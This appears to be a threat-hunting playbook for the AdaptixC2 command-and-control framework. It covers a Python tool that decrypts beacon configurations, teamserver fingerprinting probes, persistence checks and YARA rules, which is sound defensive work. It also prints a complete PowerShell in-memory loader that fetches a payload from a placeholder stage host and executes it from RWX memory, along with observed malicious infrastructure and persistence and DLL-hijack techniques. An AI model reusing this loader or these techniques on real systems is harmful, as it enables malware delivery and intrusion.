# AdaptixC2 Field Playbook

Operational reference for extracting AdaptixC2 beacon configuration, fingerprinting its infrastructure, and hunting its loaders/persistence.

## Scope and preconditions

| Task | Requires | Notes |
|---|---|---|
| Config extraction from PE | Python ≥ 3.9, `pip install pefile` | Works on x86/x64 EXE, DLL, service EXE, raw shellcode, BOF payloads |
| Config extraction from raw blob | Python ≥ 3.9 only | Use `--raw` |
| Teamserver fingerprinting | Network egress to target port | TLS cert may be self-signed — use `curl -k` |
| DNS/DoH listener probing | `dig`/`kdig` + UDP/53 or DoH egress | Requires knowledge of configured base domain |
| Loader reproduction | Windows host, PowerShell 5.1+, .NET | Not needed for pure triage |

AdaptixC2 is modular: one build may serve HTTP, SMB, TCP, DNS/DoH listeners and a "Gopher" agent family. Never assume a single callback surface exists.

## Beacon profile families

| Family | Transport | Typical fields |
|---|---|---|
| `BEACON_HTTP` | HTTPS/HTTP web C2 | servers, ports, SSL flag, method, URI(s), parameter name, UA(s), Host header(s), rotation mode, proxy |
| `BEACON_SMB` | Named pipe, peer-to-peer | intranet-only, same length-prefixed string conventions |
| `BEACON_TCP` | Raw socket | may prepend a marker byte sequence before protocol start |
| `BeaconDNS` | DNS / DoH | domain, resolvers, DoH resolvers, qtype, pkt/label size, TTL, burst params, dns_mode |
| Custom (actor-defined) | e.g. GitHub Issues API | completely different plaintext layout, same outer packing |

## Locate the packed configuration

**When to use:** You have a beacon sample and need C2 servers, URIs, headers, sleep timings, and kill dates.

1. Do not assume the blob sits at the end of the PE or at the file tail. Search section data.
2. The blob is usually in `.rdata` (compiled C/C++ beacon) or in a data section of a Go beacon.
3. Outer layout, fixed across all listener types:

```
offset 0 : uint32 LE  profile size (N)
offset 4 : N bytes    RC4-encrypted profile
offset 4+N : 16 bytes RC4 key
```

4. Beacon loader semantics (C++ reference logic):

```cpp
ULONG profileSize = packer->Unpack32();
this->encrypt_key = (PBYTE) MemAllocLocal(16);
memcpy(this->encrypt_key, packer->data() + 4 + profileSize, 16);
DecryptRC4(packer->data()+4, profileSize, this->encrypt_key, 16);
```

5. Extraction is therefore deterministic and offline: read size → take N bytes of ciphertext → take the 16 bytes immediately after → RC4 decrypt → parse plaintext.

## Parse the decrypted plaintext

**When to use:** You have decrypted bytes but do not know which listener schema applies.

| Schema | First fields | String encoding | Watch out |
|---|---|---|---|
| Current stock HTTP | 6 × LE u32 (`agent_type`, `kill_date`, `working_time`, `sleep_delay`, `jitter_delay`, `listener_type`), then 1-byte SSL flag | counted lists (u32 count + strings) for URIs, UAs, Host headers | Proxy user/pass may be present — redact before reporting |
| Legacy HTTP (2025 field order) | `agent_type` u32, SSL byte, `servers_count` u32, then [string, u32 port] pairs | u32 length prefix + bytes, trailing NUL when non-empty | Legacy parser mis-reads current builds (reads SSL flag from kill-date) |
| DNS / DoH | same 6 common u32, then `domain`, `resolvers`, `doh_resolvers`, `qtype` strings, then 7 u32 (`pkt_size`, `label_size`, `ttl`, `burst_enabled`, `burst_sleep`, `burst_jitter`, `dns_mode`), then DoH user-agent string | length-prefixed | Separate layout — never force DNS plaintext through the HTTP parser |
| Unknown / custom | — | — | Branch on sentinel strings, not on the HTTP schema |

Scalar widths in every profile: little-endian. Strings: u32 length prefix, trailing NUL included in the length.

Reference HTTP profile (stock builder defaults):

```json
{
"agent_type": 3192652105,
"use_ssl": true,
"servers_count": 1,
"servers": ["172.16.196.1"],
"ports": [4443],
"http_method": "POST",
"uri": "/uri.php",
"parameter": "X-Beacon-Id",
"user_agent": "Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0",
"http_headers": "\r\n",
"ans_pre_size": 26,
"ans_size": 47,
"kill_date": 0,
"working_time": 0,
"sleep_delay": 2,
"jitter_delay": 0,
"listener_type": 0,
"download_chunk_size": 102400
}
```

Reference HTTP profile (observed malicious build):

```json
{
"agent_type": 3192652105,
"use_ssl": true,
"servers_count": 1,
"servers": ["tech-system[.]online"],
"ports": [443],
"http_method": "POST",
"uri": "/endpoint/api",
"parameter": "X-App-Id",
"user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.160 Safari/537.36",
"http_headers": "\r\n",
"ans_pre_size": 26,
"ans_size": 47,
"kill_date": 0,
"working_time": 0,
"sleep_delay": 4,
"jitter_delay": 0,
"listener_type": 0,
"download_chunk_size": 102400
}
```

## Sliding-window extraction script

**When to use:** You need one tool that carves the blob, decrypts it, and tries every known schema.

1. Save as `adaptix_extract.py`.
2. Run against a PE (scans `.rdata`), a specific section, or a raw shellcode blob.

```python
#!/usr/bin/env python3
"""AdaptixC2 packed-config extractor (RC4 | size|ciphertext|16-byte key).

Usage:
    python3 adaptix_extract.py beacon.exe        # scans PE .rdata
    python3 adaptix_extract.py beacon.exe --section .data
    python3 adaptix_extract.py raw.bin --raw      # shellcode / non-PE
    python3 adaptix_extract.py raw.bin --raw --dump 0x1234
Preconditions: Python >= 3.9; `pip install pefile` for PE inputs only.
"""
import argparse, struct, sys

try:
    import pefile
except ImportError:
    pefile = None

OK = set(range(0x20, 0x7F)) | {0x09, 0x0A, 0x0D}


def rc4(key, data):
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for b in data:
        i = (i + 1) & 0xFF; j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) & 0xFF])
    return bytes(out)


class P:
    def __init__(self, buf): self.b, self.o = buf, 0
    def u8(self):
        v = self.b[self.o]; self.o += 1; return v
    def u32(self):
        v = struct.unpack_from('<I', self.b, self.o)[0]; self.o += 4; return v
    def s(self):
        n = self.u32(); raw = self.b[self.o:self.o + n]; self.o += n
        return (raw[:-1] if raw.endswith(b'\x00') else raw).decode('utf-8', 'replace')
    def list(self):
        n = self.u32()
        if not 0 < n < 128: raise ValueError('bad count %d' % n)
        return [self.s() for _ in range(n)]


def parse_current_http(pl):
    p = P(pl)
    cfg = {k: p.u32() for k in ('agent_type', 'kill_date', 'working_time',
                                'sleep_delay', 'jitter_delay', 'listener_type')}
    cfg['use_ssl'] = bool(p.u8())
    cfg['uris'] = p.list(); cfg['parameter'] = p.s(); cfg['user_agents'] = p.list()
    cfg['http_headers'] = p.s()
    cfg['ans_pre_size'] = p.u32(); cfg['ans_size'] = p.u32() + cfg['ans_pre_size']
    cfg['host_headers'] = p.list()
    cfg['rotation_mode'] = p.u32(); cfg['proxy_type'] = p.u32()
    cfg['proxy_host'] = p.s(); cfg['proxy_port'] = p.u32()
    cfg['proxy_username'] = p.s(); cfg['proxy_password'] = p.s()
    if p.o != len(pl): raise ValueError('trailing bytes')
    return cfg


def parse_legacy_http(pl):
    p = P(pl)
    cfg = {'agent_type': p.u32(), 'use_ssl': bool(p.u8())}
    n = p.u32(); cfg['servers'] = []; cfg['ports'] = []
    for _ in range(n):
        cfg['servers'].append(p.s()); cfg['ports'].append(p.u32())
    for k in ('http_method', 'uri', 'parameter', 'user_agent', 'http_headers'):
        cfg[k] = p.s()
    cfg['ans_pre_size'] = p.u32(); cfg['ans_size'] = p.u32() + cfg['ans_pre_size']
    for k in ('kill_date', 'working_time', 'sleep_delay', 'jitter_delay'):
        cfg[k] = p.u32()
    cfg['listener_type'] = 0; cfg['download_chunk_size'] = 0x19000
    return cfg


def parse_dns(pl):
    for variant in ('strings', 'lists'):
        p = P(pl)
        cfg = {k: p.u32() for k in ('agent_type', 'kill_date', 'working_time',
                                    'sleep_delay', 'jitter_delay', 'listener_type')}
        try:
            cfg['domain'] = p.s()
            if variant == 'strings':
                cfg['resolvers'] = p.s(); cfg['doh_resolvers'] = p.s()
            else:
                cfg['resolvers'] = p.list(); cfg['doh_resolvers'] = p.list()
            cfg['qtype'] = p.s()
            for k in ('pkt_size', 'label_size', 'ttl', 'burst_enabled',
                      'burst_sleep', 'burst_jitter', 'dns_mode'):
                cfg[k] = p.u32()
            cfg['doh_user_agent'] = p.s()
        except Exception:
            continue
        if p.o == len(pl): return cfg
    raise ValueError('not a DNS profile')


PARSERS = (('current-http', parse_current_http), ('legacy-http', parse_legacy_http),
           ('dns', parse_dns))


def printable(b):
    return sum(1 for x in b if x in OK) / max(1, len(b))


def guess_strings(pl):
    out = []
    for o in range(len(pl) - 4):
        n = struct.unpack_from('<I', pl, o)[0]
        if not 1 <= n <= 512 or o + 4 + n > len(pl): continue
        raw = pl[o + 4:o + 4 + n]
        if raw[-1] != 0: continue
        raw = raw[:-1]
        if not raw or not all(x in OK for x in raw): continue
        try: out.append((o, raw.decode('utf-8')))
        except UnicodeDecodeError: continue
    return out


def load(path, section, raw):
    if raw: return open(path, 'rb').read()
    if section:
        if not pefile: raise SystemExit('pip install pefile required')
        for s in pefile.PE(path, fast_load=True).sections:
            if s.Name.rstrip(b'\x00').decode('latin1') == section:
                return s.get_data()
        raise SystemExit('section not found')
    if pefile:
        for s in pefile.PE(path, fast_load=True).sections:
            if s.Name.rstrip(b'\x00').decode('latin1') == '.rdata':
                return s.get_data()
    return open(path, 'rb').read()


def report(name, cfg):
    print('=== profile (schema %s) ===' % name)
    for k, v in cfg.items():
        if k in ('proxy_username', 'proxy_password') and v: v = '<redacted>'
        print('  %-18s %r' % (k, v))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('path'); ap.add_argument('--section')
    ap.add_argument('--raw', action='store_true')
    ap.add_argument('--dump', type=lambda x: int(x, 0))
    a = ap.parse_args()
    if a.dump is not None:
        b = open(a.path, 'rb').read()
        n = struct.unpack_from('<I', b, a.dump)[0]
        pl = rc4(b[a.dump + 4 + n:a.dump + 20 + n], b[a.dump + 4:a.dump + 4 + n])
        for nm, fn in PARSERS:
            try: report(nm, fn(pl)); return 0
            except Exception: pass
        sys.stdout.buffer.write(pl); return 0
    blob = load(a.path, a.section, a.raw)
    hits = 0
    for o in range(len(blob) - 20):
        n = struct.unpack_from('<I', blob, o)[0]
        if n == 0 or n > len(blob) - o - 20: continue
        pl = rc4(blob[o + 4 + n:o + 20 + n], blob[o + 4:o + 4 + n])
        if printable(pl) < 0.25: continue
        for nm, fn in PARSERS:
            try: cfg = fn(pl)
            except Exception: continue
            print('--- offset 0x%x (section-relative) ---' % o)
            report(nm, cfg); hits += 1; break
        else:
            g = guess_strings(pl)
            if len(g) >= 3:
                print('--- offset 0x%x : unknown schema, strings ---' % o)
                for off, s in g: print('  0x%x %r' % (off, s))
                hits += 1
    if not hits:
        print('no packed profile recovered'); return 1
    return 0


if __name__ == '__main__':
    raise SystemExit(main())
```

3. Expected output shape:

```
--- offset 0x60 (section-relative) ---
=== profile (schema current-http) ===
  agent_type         3192652105
  use_ssl            True
  uris               ['/endpoint/api']
  parameter          'X-App-Id'
  user_agents        ['Mozilla/5.0 ...']
  sleep_delay        4
```

## Handle custom (non-HTTP) listener schemas

**When to use:** The outer RC4 blob is found and decrypts cleanly, but every built-in parser fails.

1. Detect the outer blob exactly as normal — packing is shared by all listener types.
2. After decryption, branch on sentinel strings instead of forcing the HTTP schema.
3. Good sentinels: `api.github.com`, `/issues?state=open`, HTTP verbs and URIs, named-pipe path strings, valid server/port arrays.
4. If a parser fails but the plaintext contains coherent length-prefixed UTF-8 strings, keep the sample and attempt alternative schemas instead of discarding it as a false positive (the script's `unknown-schema` branch does this).

Observed custom GitHub-transport profile fields (March 2026 campaign): `repo_owner`, `repo_name`, `api_host` (e.g. `api.github.com`), `auth_token`, `issues_api_path`, plus `kill_date` / `working_time` / `sleep_delay` / `jitter`. In that chain the beacon read its external address from `ipinfo.io` because the GitHub API never shows the victim's source IP.

## Network fingerprinting

**When to use:** You have infrastructure indicators and want to confirm or pivot.

| Surface | Indicator | Probe |
|---|---|---|
| HTTP | POST to operator URIs (`/uri.php`, `/endpoint/api`) | `curl -sk -o /dev/null -D- https://HOST:PORT/uri.php` |
| HTTP | Custom beacon-ID header (`X-Beacon-Id`, `X-App-Id`) | Grep proxy logs: `grep -Ei 'X-Beacon-Id\|X-App-Id' access.log` |
| HTTP | UA imitating Firefox 20 or modern Chrome | `grep -Ei 'rv:20.0\|Chrome/1[0-9]{2}\.' access.log` |
| HTTP | Polling cadence | Derive from `sleep_delay` + `jitter_delay` in the profile |
| SMB | Named-pipe listener for constrained egress | `net use \\HOST\IPC$` / named-pipe enumeration |
| TCP | Marker bytes precede protocol start | Capture first bytes per destination port |
| DNS/DoH | Authoritative answers (`AA=true`) | `dig +noall +answer +adflag TXT aaaa.<sub>.<domain>` |
| DNS/DoH | Short labels answered `TXT OK` | `dig +noall +answer TXT a.b.<domain>` |

Clustering tips for rotated beacons: group on uncommon header names, response-size patterns (`ans_pre_size`/`ans_size` = 26/47 in stock builds), TLS session reuse, and inter-callback timing. A single host may fan out over several URI/UA/Host combinations.

## Teamserver defaults and pivots

**When to use:** You have a host/port and want to confirm it is an AdaptixC2 teamserver.

Current upstream `profile.yaml` defaults: teamserver `0.0.0.0:4321`, endpoint `/endpoint`, TLS material `server.rsa.crt` / `server.rsa.key`, extenders for HTTP, SMB, TCP, DNS, Beacon agent, Gopher.

Fingerprint responses:

```
HTTP/1.1 404 Not Found
Server: AdaptixC2
Adaptix-Version: v1.2
```

Stock 404 body contains `AdaptixC2 404` and `You need to enter the correct connection details`.

Verification command:

```bash
curl -sk -D- https://TARGET:4321/nonexistent-endpoint -o body.txt
grep -Ei 'Server: AdaptixC2|Adaptix-Version' - <<< "$(curl -sk -D- https://TARGET:4321/x -o /dev/null)"
grep -F 'You need to enter the correct connection details' body.txt
```

Seed pivots: internet-wide scans in 2026 found many exposed teamservers on `4321` and many beacon listeners on `43211`. Treat both as pivots, not as exhaustive coverage.

DNS listener notes: the current BeaconDNS extender answers authoritatively; queries that do not match the beacon protocol shape (notably names with fewer than 5 labels before the configured domain) are commonly answered with TXT `OK`. If the configured base TTL is left at zero the listener uses a 10-second base with up to 59 seconds of jitter — short-label active probes are therefore useful when no HTTP listener is exposed.

## In-memory PowerShell loader

**When to use:** You need to reproduce or recognize the common staging chain.

1. Download an encoded payload (`Invoke-RestMethod` or `WebClient`), decode Base64/XOR.
2. Allocate unmanaged memory, copy the shellcode, flip protection to `0x40` (`PAGE_EXECUTE_READWRITE`) via `VirtualProtect`.
3. Execute through .NET dynamic invocation: `Marshal.GetDelegateForFunctionPointer` + `delegate.Invoke()`.

```powershell
$bytes  = (Invoke-RestMethod -Uri 'http://STAGEHOST/stage.txt') | ConvertFrom-Base64
$ptr    = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($bytes.Length)
[System.Runtime.InteropServices.Marshal]::Copy($bytes, 0, $ptr, $bytes.Length)

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class NX {
  [DllImport("kernel32.dll", SetLastError=true)]
  public static extern bool VirtualProtect(IntPtr addr, uint size, uint newProt, out IntPtr old);
}
'@

$old = [IntPtr]::Zero
[NX]::VirtualProtect($ptr, $bytes.Length, 0x40, [ref]$old) | Out-Null

$fn  = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($ptr, [System.IntPtr])
$fn.Invoke()
```

Detection hook: `VirtualProtect` flipping to `PAGE_EXECUTE_READWRITE` inside `powershell.exe`, plus `GetDelegateForFunctionPointer` in the same process.

## Trojanized-binary loader chain

**When to use:** The sample is a signed third-party binary rather than a script.

Observed pattern (2026 campaign): trojanized SumatraPDF executable redirects `_security_init_cookie` into attacker code instead of patching the entry point → API resolution by Adler-32 hash → decoy PDF download → second-stage shellcode fetch → AES-128-CBC decryption via WinCrypt (`CryptDeriveKey` from a hardcoded seed) → reflective execution of an Adaptix beacon in memory.

Triage tells: `_security_init_cookie` cross-reference pointing at non-CRT code; unusual `.text` entropy; embedded PDF content plus network code in one binary.

## Persistence

| Mechanism | Detail | Check |
|---|---|---|
| Startup folder shortcut | `.lnk` relaunching a loader at logon | `dir "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"` |
| Registry Run key | `HKCU`/`HKLM\...\CurrentVersion\Run`, benign name like `Updater` | `reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"` |
| DLL search-order hijack | `msimg32.dll` dropped for susceptible processes | `dir "%APPDATA%\Microsoft\Windows\Templates\msimg32.dll"` |
| Scheduled task | Benign-looking names `\MSDNSvc`, `\MicrosoftUDN`, ~2-hour relaunch | `schtasks /query /fo LIST /v \| findstr /i "MSDNSvc MicrosoftUDN"` |

DLL-hijack note: dropping `msimg32.dll` under the user-writable `Templates` folder targets processes that load it relative to that path — confirm the victim binary's search order before assuming exploitation.

## Host and log hunting commands

```bash
# Run keys on a suspect host
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"

# Scheduled tasks
schtasks /query /fo LIST /v | findstr /i "MSDNSvc MicrosoftUDN"

# PowerShell loader artifacts
dir /s /b "%APPDATA%\update.ps1" "%APPDATA%\loader.ps1"

# Startup shortcut
dir "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\*.lnk"

# User-writable DLL drop
dir "%APPDATA%\Microsoft\Windows\Templates\msimg32.dll"

# Proxy / web log hunting
grep -Ei 'X-Beacon-Id|X-App-Id|/uri\.php|/endpoint/api' access.log
grep -Ei 'Server: AdaptixC2|Adaptix-Version|AdaptixC2 404' access.log

# GitHub-as-C2 chain
grep -E '/repos/.*/issues|/issues\?state=open' access.log
grep -E 'ipinfo\.io' access.log

# PowerShell script block logging for RW->RX transitions
grep -Ei 'VirtualProtect|GetDelegateForFunctionPointer' powershell.log
```

## OpSec fields and clustering

| Field | Meaning | Use |
|---|---|---|
| `kill_date` | timestamp after which the agent self-expires | explains hard cut-off in beaconing; cluster by |
| `working_time` | hours of day the agent should be active | explains quiet periods; cluster by |
| `sleep_delay` / `jitter_delay` | poll interval and jitter | predict callback timing windows |
| `ans_pre_size` / `ans_size` | response parsing sizes (26/47 in stock HTTP) | correlate response-size patterns in proxy logs |
| `rotation_mode` | 0 = sequential, 1 = random (URI/UA/Host/server rotation) | explains multiple callback paths per host |

## YARA leads

**When to use:** Static triage of an unknown file that may be an Adaptix beacon or loader.

1. Start from published basic rules for C/C++ and Go beacons plus loader API-hashing constants.
2. Complement with rules matching the `[size | ciphertext | 16-byte key]` layout in `.rdata`, the default HTTP profile strings, and server-side markers.

```yara
rule AdaptixC2_PackedProfile {
    meta:
        description = "AdaptixC2 RC4-packed beacon configuration (size|ciphertext|16-byte key)"
    strings:
        $prof = "Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0" ascii
        $api  = "/endpoint/api" ascii
        $mark = "X-Beacon-Id" ascii
        $mark2= "X-App-Id" ascii
        $srv  = "AdaptixC2 404" ascii
        $srv2 = "You need to enter the correct connection details" ascii
        $srv3 = "Adaptix-Version" ascii
        $gh   = "api.github.com" ascii
        $gh2  = "/issues?state=open" ascii
        $ip   = "ipinfo.io" ascii
    condition:
        uint32(0) == 0x5A4D and 2 of them
}
```

3. For raw shellcode and BOF payloads (no PE header), drop the `uint32(0) == 0x5A4D` clause.
4. Keep the RC4 key out of published reports — current HTTP profiles may embed proxy credentials.
